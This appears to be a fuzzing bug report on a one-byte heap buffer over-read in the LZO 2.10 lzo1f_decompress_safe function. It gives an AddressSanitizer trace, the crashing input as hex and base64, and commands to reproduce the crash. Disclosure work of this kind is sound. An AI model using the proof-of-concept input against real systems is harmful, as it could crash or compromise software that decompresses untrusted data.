# lzo

## Description

A **heap buffer overflow** vulnerability exists in the `lzo1f_decompress_safe` function of the LZO compression library (`lzo-2.10/src/lzo1f_d.ch`, line 112). The vulnerability is triggered during decompression when processing malformed input, leading to a read operation just past the end of a heap-allocated buffer.



## libfuzzer report

```plaintext
==13==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x50400000e9b5 at pc 0x5fb8ceaff263 bp 0x7fff175f8620 sp 0x7fff175f8618
READ of size 1 at 0x50400000e9b5 thread T0
SCARINESS: 12 (1-byte-read-heap-buffer-overflow)
    #0 0x5fb8ceaff262 in lzo1f_decompress_safe /src/lzo-2.10/src/lzo1f_d.ch:112:30
    #1 0x5fb8ceafb93c in LLVMFuzzerTestOneInput /src/lzo_decompress_target.c:82:7
    #2 0x5fb8ce9b02e0 in fuzzer::Fuzzer::ExecuteCallback(unsigned char const*, unsigned long) /src/llvm-project/compiler-rt/lib/fuzzer/FuzzerLoop.cpp:614:13
    #3 0x5fb8ce9afb05 in fuzzer::Fuzzer::RunOne(unsigned char const*, unsigned long, bool, fuzzer::InputInfo*, bool, bool*) /src/llvm-project/compiler-rt/lib/fuzzer/FuzzerLoop.cpp:516:7
    #4 0x5fb8ce9b12e5 in fuzzer::Fuzzer::MutateAndTestOne() /src/llvm-project/compiler-rt/lib/fuzzer/FuzzerLoop.cpp:760:19
    #5 0x5fb8ce9b2075 in fuzzer::Fuzzer::Loop(std::__Fuzzer::vector<fuzzer::SizedFile, std::__Fuzzer::allocator<fuzzer::SizedFile>>&) /src/llvm-project/compiler-rt/lib/fuzzer/FuzzerLoop.cpp:905:5
    #6 0x5fb8ce9a0ebb in fuzzer::FuzzerDriver(int*, char***, int (*)(unsigned char const*, unsigned long)) /src/llvm-project/compiler-rt/lib/fuzzer/FuzzerDriver.cpp:914:6
    #7 0x5fb8ce9cc292 in main /src/llvm-project/compiler-rt/lib/fuzzer/FuzzerMain.cpp:20:10
    #8 0x72812be9b082 in __libc_start_main (/lib/x86_64-linux-gnu/libc.so.6+0x24082) (BuildId: 0323ab4806bee6f846d9ad4bccfc29afdca49a58)
    #9 0x5fb8ce99373d in _start (/out/lzo_decompress_target+0x4073d)

DEDUP_TOKEN: lzo1f_decompress_safe--LLVMFuzzerTestOneInput--fuzzer::Fuzzer::ExecuteCallback(unsigned char const*, unsigned long)
0x50400000e9b5 is located 0 bytes after 37-byte region [0x50400000e990,0x50400000e9b5)
allocated by thread T0 here:
    #0 0x5fb8ceabc0af in malloc /src/llvm-project/compiler-rt/lib/asan/asan_malloc_linux.cpp:68:3
    #1 0x5fb8ceb063d3 in operator new(unsigned long) cxa_noexception.cpp
    #2 0x5fb8ce9afb05 in fuzzer::Fuzzer::RunOne(unsigned char const*, unsigned long, bool, fuzzer::InputInfo*, bool, bool*) /src/llvm-project/compiler-rt/lib/fuzzer/FuzzerLoop.cpp:516:7
    #3 0x5fb8ce9b12e5 in fuzzer::Fuzzer::MutateAndTestOne() /src/llvm-project/compiler-rt/lib/fuzzer/FuzzerLoop.cpp:760:19
    #4 0x5fb8ce9b2075 in fuzzer::Fuzzer::Loop(std::__Fuzzer::vector<fuzzer::SizedFile, std::__Fuzzer::allocator<fuzzer::SizedFile>>&) /src/llvm-project/compiler-rt/lib/fuzzer/FuzzerLoop.cpp:905:5
    #5 0x5fb8ce9a0ebb in fuzzer::FuzzerDriver(int*, char***, int (*)(unsigned char const*, unsigned long)) /src/llvm-project/compiler-rt/lib/fuzzer/FuzzerDriver.cpp:914:6
    #6 0x5fb8ce9cc292 in main /src/llvm-project/compiler-rt/lib/fuzzer/FuzzerMain.cpp:20:10
    #7 0x72812be9b082 in __libc_start_main (/lib/x86_64-linux-gnu/libc.so.6+0x24082) (BuildId: 0323ab4806bee6f846d9ad4bccfc29afdca49a58)

DEDUP_TOKEN: __interceptor_malloc--operator new(unsigned long)--fuzzer::Fuzzer::RunOne(unsigned char const*, unsigned long, bool, fuzzer::InputInfo*, bool, bool*)
SUMMARY: AddressSanitizer: heap-buffer-overflow /src/lzo-2.10/src/lzo1f_d.ch:112:30 in lzo1f_decompress_safe
Shadow bytes around the buggy address:
  0x50400000e700: fa fa 00 00 00 00 00 00 fa fa 00 00 00 00 00 fa
  0x50400000e780: fa fa 00 00 00 00 00 fa fa fa fa fa fa fa fa fa
  0x50400000e800: fa fa 00 00 00 00 00 00 fa fa fa fa fa fa fa fa
  0x50400000e880: fa fa 00 00 00 00 00 fa fa fa fa fa fa fa fa fa
  0x50400000e900: fa fa 00 00 00 00 00 00 fa fa fa fa fa fa fa fa
=>0x50400000e980: fa fa 00 00 00 00[05]fa fa fa fa fa fa fa fa fa
  0x50400000ea00: fa fa 00 00 00 00 00 00 fa fa fa fa fa fa fa fa
  0x50400000ea80: fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa
  0x50400000eb00: fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa
  0x50400000eb80: fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa
  0x50400000ec00: fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa
Shadow byte legend (one shadow byte represents 8 application bytes):
  Addressable:           00
  Partially addressable: 01 02 03 04 05 06 07
  Heap left redzone:       fa
  Freed heap region:       fd
  Stack left redzone:      f1
  Stack mid redzone:       f2
  Stack right redzone:     f3
  Stack after return:      f5
  Stack use after scope:   f8
  Global redzone:          f9
  Global init order:       f6
  Poisoned by user:        f7
  Container overflow:      fc
  Array cookie:            ac
  Intra object redzone:    bb
  ASan internal:           fe
  Left alloca redzone:     ca
  Right alloca redzone:    cb
==13==ABORTING
MS: 3 CrossOver-PersAutoDict-CrossOver- DE: "\001\000\000\000\000\000\000\003"-; base unit: 2993bcf57fa0206cb6e142579b84c5a92376028b
0x0,0x1,0x0,0x0,0x0,0x0,0x0,0x0,0x3,0x3b,0x0,0x0,0x0,0x0,0x20,0x20,0x20,0x20,0x20,0x10,0x0,0x0,0x20,0x20,0x20,0x20,0x20,0x20,0x20,0x20,0x20,0x20,0x20,0x20,0x20,0x0,0x20,
\000\001\000\000\000\000\000\000\003;\000\000\000\000     \020\000\000             \000
artifact_prefix='./'; Test unit written to ./crash-1ba8ffdb4dcd59bce344b96b5328f71ce0940955
Base64: AAEAAAAAAAADOwAAAAAgICAgIBAAACAgICAgICAgICAgICAAIA==
```

## reproduce

`gcc -o lzo_decompress lzo_decompress_target.c -I/usr/local/include -L/usr/local/lib -l lzo2`

`./lzo_decompress poc.lzo`